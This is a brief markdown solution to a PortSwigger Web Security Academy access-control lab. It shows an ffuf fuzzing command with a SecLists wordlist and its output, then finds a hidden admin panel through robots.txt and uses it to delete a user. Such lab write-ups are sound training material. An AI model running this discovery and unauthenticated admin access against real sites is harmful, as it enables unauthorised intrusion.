## APPRENTICE

<details>
<summary>

### Lab: [Unprotected admin functionality](https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality)

</summary>

***This lab has an unprotected admin panel.<br>
Solve the lab by deleting the user `carlos`.***

- Solution

    ```
    ffuf -u 'https://<uuid>.web-security-academy.net/FUZZ' \
         -w Developer/wordlist/SecLists/Fuzzing/fuzz-Bo0oM.txt
    ```

    After running the above command we get an interisting endpoint.

    ```
    login                   [Status: 200, Size: 3133, Words: 1309, Lines: 64, Duration: 65ms]
    login/                  [Status: 200, Size: 3133, Words: 1309, Lines: 64, Duration: 63ms]
    logout                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 64ms]
    logout/                 [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 64ms]
    robots.txt              [Status: 200, Size: 45, Words: 3, Lines: 3, Duration: 72ms]
    ```

    Looking the `/robots.txt` endpoint we get `Disallow: /administrator-panel`.
    After accessing the admin panel we are able to delete poor carlos.


</details>

